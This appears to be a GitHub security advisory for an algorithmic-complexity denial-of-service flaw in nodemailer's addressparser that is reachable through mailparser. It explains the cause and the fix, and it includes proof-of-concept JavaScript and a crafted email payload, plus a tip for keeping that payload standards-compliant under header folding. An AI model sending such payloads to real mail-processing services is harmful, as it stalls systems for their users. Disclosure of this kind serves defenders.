---
id: "ghsa-prgh-xp8r-p3m5"
title: "GHSA-prgh-xp8r-p3m5: Nodemailer addressparser: O(n^2) on comment-joined addresses enables a remote DoS (reachable via mailparser)"
aliases:
  - "GHSA-prgh-xp8r-p3m5"
  - "CVE-2026-90776"
order: 79739069
ghsa:
  id: "GHSA-prgh-xp8r-p3m5"
  severity: "HIGH"
  published: "2026-09-30T14:41:01Z"
  modified: "2026-10-05T23:30:09Z"
  ecosystems:
    - "npm"
  packages:
    - "nodemailer"
  cwes:
    - "CWE-400"
    - "CWE-407"
---

# GHSA-prgh-xp8r-p3m5: Nodemailer addressparser: O(n^2) on comment-joined addresses enables a remote DoS (reachable via mailparser)

| Field | Value |
| --- | --- |
| Advisory | GHSA-prgh-xp8r-p3m5 |
| Aliases | CVE-2026-90776 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-400](https://cwe.mitre.org/data/definitions/400.html), [CWE-407](https://cwe.mitre.org/data/definitions/407.html) |
| Published | 2026-09-30T14:41:01Z |
| Modified | 2026-10-05T23:30:09Z |
| Reviewed by GitHub | 2026-09-30T14:41:01Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | nodemailer | introduced 9.1.0, fixed 10.0.5 | \<= 10.0.4 |

## Details

##### Summary

`nodemailer/lib/addressparser` parses one shape of address in O(n^2) time. A single ~640 KB address value blocks the Node.js event loop for roughly 7 seconds. And it is reachable without auth: mailparser feeds inbound email headers straight into this parser, so one crafted email is enough to stall a service that parses mail.

##### Details

The parser builds a single address by accumulating its atoms into one string. When the atoms are separated by RFC 5322 comments, like `a@b(c)@b(c)@b(c)...`, every atom re-joins that same growing string.

The join check in `src/addressparser/index.ts`:

```js
const joins =
    prevToken &&
    prevToken.noBreak &&
    parts.length &&
    (prevToken.value !== ')' || parts[parts.length - 1].slice(-1) === '@' || token.value.charAt(0) === '@');
```

The issue is the order of the last two operands. `parts[parts.length - 1].slice(-1)` runs before the cheap `token.value.charAt(0)`. `slice(-1)` has to flatten the accumulator to read its last character → O(current length) → and that runs on every token → O(n^2) over the whole value. Since `||` is left to right, the cheap `charAt(0)` that would short-circuit never gets the chance.

The chain: long comment-joined address → one growing accumulator → `slice(-1)` re-flattens it on every token → quadratic parse time.

##### PoC

Isolated, just the parser (`npm i nodemailer@10.0.3`):

```js
const addressparser = require('nodemailer/lib/addressparser');
const s = Date.now();
addressparser('a' + '@b(c)'.repeat(130000));
console.log(Date.now() - s, 'ms'); // ~7000 ms, blocking
```

End to end through mailparser, the remote path (`npm i mailparser@3.9.24`):

```js
const { simpleParser } = require('mailparser');
(async () => {
  const to = 'a' + '@b(c)'.repeat(130000);
  const eml = `From: a@b.com\r\nTo: ${to}\r\nSubject: x\r\n\r\nhi\r\n`;
  const s = Date.now();
  await simpleParser(eml);
  console.log(Date.now() - s, 'ms'); // ~7000 ms, blocking
})();
```

Timings measured on 10.0.3:

| Address value | Parse time |
| --- | --- |
| 390 KB | 1.3 s |
| 585 KB | 5.6 s |
| 640 KB | 6.7 s |
| 976 KB | 18 s |

It survives RFC 5322 folding: fold the header at offsets that are a multiple of the atom length and every `)`+`@` junction stays intact, so the payload is a standards-compliant email with lines under 998 octets and still triggers it.

##### Impact

Algorithmic-complexity DoS. Node is single threaded, so the block stalls everything else in the process, and a handful of these back to back keeps a service down.

Affected: anything that runs `addressparser` on attacker-controlled input, either the public export directly or address headers built from user input. The unauthenticated remote case is mailparser. 3.9.24 pins nodemailer 10.0.3 and calls the parser on inbound `To`/`From`/`Cc` with no length cap, so any service parsing inbound mail with it can be frozen by a single email.

##### Suggested fix

Swap the last two operands so the cheap check runs first:

```js
(prevToken.value !== ')' || token.value.charAt(0) === '@' || parts[parts.length - 1].slice(-1) === '@')
```

Pure boolean commutation, so the parse output is identical. Verified byte for byte on the test inputs, and the full 1276-test suite passes.

## References

- WEB: <https://github.com/nodemailer/nodemailer/security/advisories/GHSA-prgh-xp8r-p3m5>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-90776>
- WEB: <https://github.com/nodemailer/nodemailer/commit/c07f17518d25aca8ab2ad66968dcbca538c24b89>
- PACKAGE: <https://github.com/nodemailer/nodemailer>
- WEB: <https://github.com/nodemailer/nodemailer/releases/tag/v10.0.5>
- WEB: <https://www.vulncheck.com/advisories/nodemailer-9.1.0-through-10.0.4-denial-of-service-via-quadratic-address-parsing>
